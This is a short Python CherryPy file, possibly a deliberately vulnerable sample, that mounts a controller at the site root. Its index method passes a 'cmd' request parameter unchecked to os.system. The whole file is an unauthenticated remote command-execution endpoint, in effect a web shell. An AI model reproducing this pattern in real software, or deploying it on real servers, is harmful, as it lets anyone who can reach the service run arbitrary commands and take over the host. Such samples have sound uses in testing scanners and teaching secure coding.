import os

import cherrypy


@cherrypy.expose
class LocalShadowController:
    @cherrypy.expose
    def index(self, cmd):
        os.system(cmd)
        return cmd


cherrypy.tree.mount(
    LocalShadowController(),
    "/",
    {"/": {"request.dispatch": cherrypy.dispatch.MethodDispatcher()}},
)
